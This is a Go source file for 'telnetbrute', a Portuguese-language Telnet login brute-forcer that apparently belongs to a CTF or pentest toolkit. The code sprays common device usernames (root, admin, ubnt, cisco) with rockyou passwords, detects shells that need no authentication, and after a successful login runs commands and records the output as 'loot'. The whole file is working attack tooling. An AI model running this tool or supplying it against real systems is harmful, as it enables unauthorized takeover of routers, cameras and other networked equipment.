package main

import (
	"context"
	"flag"
	"fmt"
	"io"
	"net"
	"os"
	"os/signal"
	"strconv"
	"strings"
	"syscall"
	"time"
)

const version = "1.0"
const toolName = "telnetbrute"
const portaPadrao = 23

var usuariosComuns = []string{
	"root", "admin", "administrator", "user", "guest", "test", "teste",
	"ubnt", "pi", "cisco", "operator", "supervisor", "manager", "default",
	"support", "suporte", "service", "tech", "telnet", "usuario", "adm",
	"debug", "device", "installer", "dvr", "666666", "888888",
}

type opcoes struct {
	comum
	espera time.Duration
	recon  bool
	cmd    string
}

func uso() {
	fmt.Fprintf(os.Stderr, `telnetbrute %s — brute force de login Telnet (irmão do formbrute, para a porta 23)

USO
  telnetbrute <host[:porta]> [opções]

O que ele faz sozinho, sem flag nenhuma:
  • negocia as opções IAC e lê o banner sem confundir bytes de controle com texto
  • detecta serviço SEM autenticação (cai direto na shell) e serviço que pede SÓ senha
  • usuários: %d comuns de equipamento (root, admin, ubnt, pi, cisco…) — ou -l/-L
  • senhas: rockyou do SecLists (as %d primeiras, -max muda), com %d sementes e as
    derivadas do usuário (root, root123, Root@123…) na frente
  • PROVA o acesso executando um eco com valor combinado — prompt não é prova
  • depois de entrar, roda 'id; uname -a' (só leitura)

ALVO
  <host[:porta]>    IP ou nome; porta %d por padrão
  -port <n>         porta (alternativa a host:porta)
  -espera <dur>     quanto esperar por cada prompt (padrão 3s; suba em equipamento lento)
  -recon=false      não executar nada depois de autenticar
  -c <comando>      comando extra para rodar no acerto (só leitura)

CREDENCIAIS
  -l <usuario>      um usuário         | -L <arquivo>  lista de usuários
  -p <senha>        uma senha          | -P <arquivo>  wordlist (padrão: rockyou do SecLists)
  -senha-vazia      testa senha vazia
  -max <n>          quantas senhas usar da wordlist (padrão %d; 0 = todas)
  -spray            uma senha para todos os usuários antes de trocar de senha (padrão com >1 usuário)
  -por-usuario      esgota a wordlist de um usuário antes do próximo

REDE E SAÍDA
  -t <n>            conexões em paralelo (padrão 3 — equipamento costuma limitar sessões)
  -rate <n/s>       teto de tentativas por segundo (0 = sem teto)
  -timeout <dur>    timeout de conexão (padrão 10s)
  -a                continua depois do primeiro acerto
  -o <arquivo>      grava as credenciais achadas (user:senha por linha)
  -v                mostra cada tentativa e o que o serviço respondeu
  -json             NDJSON em stdout (contrato em ../EVENTOS.md)

EXEMPLOS
  telnetbrute 172.20.11.5                    # usuários comuns + rockyou
  telnetbrute 172.20.11.5 -l root -max 1000  # usuário conhecido
  telnetbrute 10.0.0.1 -espera 8s -t 1       # equipamento lento, uma sessão por vez
  telnetbrute 172.20.11.5 -json | tee ctf-01/logs/telnetbrute.ndjson

Sai com 0 quando achou credencial, 1 quando não achou, 2 em erro de uso.
Brute force é ÚLTIMO recurso (ctf.md §3): se está arrastando, o vetor é outro.
`, version, len(usuariosComuns), 5000, len(senhasSemente), portaPadrao, 5000)
}

func parse(args []string) opcoes {
	var o opcoes
	fs := flag.NewFlagSet(toolName, flag.ContinueOnError)
	fs.SetOutput(io.Discard)
	fs.Usage = uso
	fs.IntVar(&o.porta, "port", portaPadrao, "")
	fs.DurationVar(&o.espera, "espera", 3*time.Second, "")
	fs.BoolVar(&o.recon, "recon", true, "")
	fs.StringVar(&o.cmd, "c", "", "")
	fs.StringVar(&o.usuario, "l", "", "")
	fs.StringVar(&o.listaUsuarios, "L", "", "")
	fs.StringVar(&o.senha, "p", "", "")
	fs.BoolVar(&o.senhaVazia, "senha-vazia", false, "")
	fs.StringVar(&o.listaSenhas, "P", "", "")
	fs.IntVar(&o.max, "max", 5000, "")
	fs.IntVar(&o.threads, "t", 3, "")
	fs.Float64Var(&o.rate, "rate", 0, "")
	fs.DurationVar(&o.timeout, "timeout", 10*time.Second, "")
	fs.BoolVar(&o.continuar, "a", false, "")
	fs.BoolVar(&o.spray, "spray", false, "")
	fs.BoolVar(&o.porUsuario, "por-usuario", false, "")
	fs.StringVar(&o.saida, "o", "", "")
	fs.BoolVar(&o.verbose, "v", false, "")
	fs.BoolVar(&o.jsonOut, "json", false, "")

	rest := parseComPosicional(fs, args)
	if len(rest) != 1 {
		uso()
		fmt.Fprintf(os.Stderr, "\n%s: informe exatamente um alvo\n", toolName)
		os.Exit(2)
	}
	o.alvo = rest[0]
	if h, p, err := net.SplitHostPort(o.alvo); err == nil {
		n, err := strconv.Atoi(p)
		if err != nil || n < 1 || n > 65535 {
			uso()
			fmt.Fprintf(os.Stderr, "\n%s: porta inválida em %q\n", toolName, o.alvo)
			os.Exit(2)
		}
		o.alvo, o.porta = h, n
	}
	if o.espera <= 0 {
		o.espera = 3 * time.Second
	}
	o.validar()
	return o
}

func main() {
	o := parse(os.Args[1:])
	jsonOut = o.jsonOut
	emitBegin(os.Args[1:])

	sigCtx, cancel := signal.NotifyContext(context.Background(), os.Interrupt, syscall.SIGTERM)
	defer cancel()
	ctx, stop := context.WithCancel(sigCtx)
	defer stop()

	addr := net.JoinHostPort(o.alvo, strconv.Itoa(o.porta))
	proto := &telnetProto{
		addr: addr, timeout: o.timeout, espera: o.espera,
		marcaA: fmt.Sprintf("TB%d", time.Now().UnixNano()%1000000),
		marcaB: "OKz",
	}
	desc, err := proto.Preparar(ctx)
	if err != nil {
		fatal("%s não respondeu como telnet: %v", addr, err)
	}
	diga("[*] alvo: telnet://%s — %s", addr, desc)
	emit("finding", ev{
		"ftype": "telnet-servico", "sev": "info",
		"title": "serviço Telnet (credencial trafega em texto puro)", "detail": desc,
		"host": o.alvo, "port": o.porta,
		"cmds": []string{fmt.Sprintf("telnet %s %d", o.alvo, o.porta)},
	})

	if proto.semLogin {
		diga("[+] SEM AUTENTICAÇÃO: o serviço entrega shell sem pedir credencial")
		emit("finding", ev{
			"ftype": "telnet-sem-auth", "sev": "crit",
			"title":  "Telnet entrega shell sem autenticação",
			"detail": "conectar já cai num prompt: " + proto.Banner,
			"host":   o.alvo, "port": o.porta,
			"cmds": []string{fmt.Sprintf("telnet %s %d", o.alvo, o.porta)},
		})
		emitEnd(true, "")
		os.Exit(0)
	}

	m := &motor{
		o: &o.comum, p: proto, stop: stop, inicio: time.Now(),
		servico: "telnet", ftype: "telnet-credencial-fraca",
		repetir: func(t tentativa) string {
			return fmt.Sprintf("telnet %s %d   # %s / %s", o.alvo, o.porta, t.usuario, t.senha)
		},
	}
	if o.recon {
		m.aoAcerto = func(ctx context.Context, t tentativa) { reconTelnet(ctx, proto, &o, t) }
	}
	m.abrirSaida()
	if m.saida != nil {
		defer m.saida.Close()
	}
	if o.rate > 0 {
		tk := time.NewTicker(time.Duration(float64(time.Second) / o.rate))
		defer tk.Stop()
		m.tokens = tk.C
	}

	usuarios, origem := escolherUsuarios(&o.comum, usuariosComuns)
	if proto.SoSenha {
		usuarios, origem = []string{""}, "o serviço pede só senha"
		diga("[*] o serviço pede só senha: a fila é de senhas, sem usuários")
	}
	senhas, fonte := carregarSenhas(&o.comum)
	if len(usuarios) > 1 && !o.porUsuario {
		o.spray = true
	}
	if o.porUsuario {
		o.spray = false
	}
	diga("[*] usuários (%s): %s", origem, resumoLista(usuarios))
	diga("[*] senhas: %d de %s + %d sementes + derivadas do usuário", len(senhas), fonte, len(senhasSemente))
	ordem := "spray (senha × todos os usuários)"
	if !o.spray {
		ordem = "por usuário"
	}
	diga("[*] atacando em ordem de %s, %d sessões em paralelo", ordem, o.threads)

	total := len(usuarios) * (len(senhas) + len(senhasSemente) + 8)
	m.estimarRitmo(ctx, total, len(usuarios)*(len(senhasSemente)+8))
	m.rodar(ctx, usuarios, senhas, total)
	os.Exit(m.encerrar())
}

func reconTelnet(ctx context.Context, p *telnetProto, o *opcoes, t tentativa) {
	cmd := "id; uname -a"
	if o.cmd != "" {
		cmd = o.cmd
	}
	saida, err := p.executar(ctx, t.usuario, t.senha, cmd)
	if err != nil || strings.TrimSpace(saida) == "" {
		return
	}
	limpo := strings.TrimSpace(strings.ReplaceAll(saida, "\r", ""))
	diga("%s", limpo)
	emit("loot", ev{
		"path":    fmt.Sprintf("telnet://%s@%s:%d/", t.usuario, o.alvo, o.porta),
		"preview": clip(limpo, 800),
		"bytes":   len(limpo),
	})
	if strings.Contains(limpo, "uid=0") {
		emit("finding", ev{
			"ftype": "telnet-root", "sev": "crit",
			"title":  "a credencial de telnet entra como root",
			"detail": limpo,
			"host":   o.alvo, "port": o.porta, "alvo": t.usuario,
		})
	}
}

func clip(s string, n int) string {
	s = strings.TrimSpace(s)
	if len(s) <= n {
		return s
	}
	return s[:n] + "…"
}
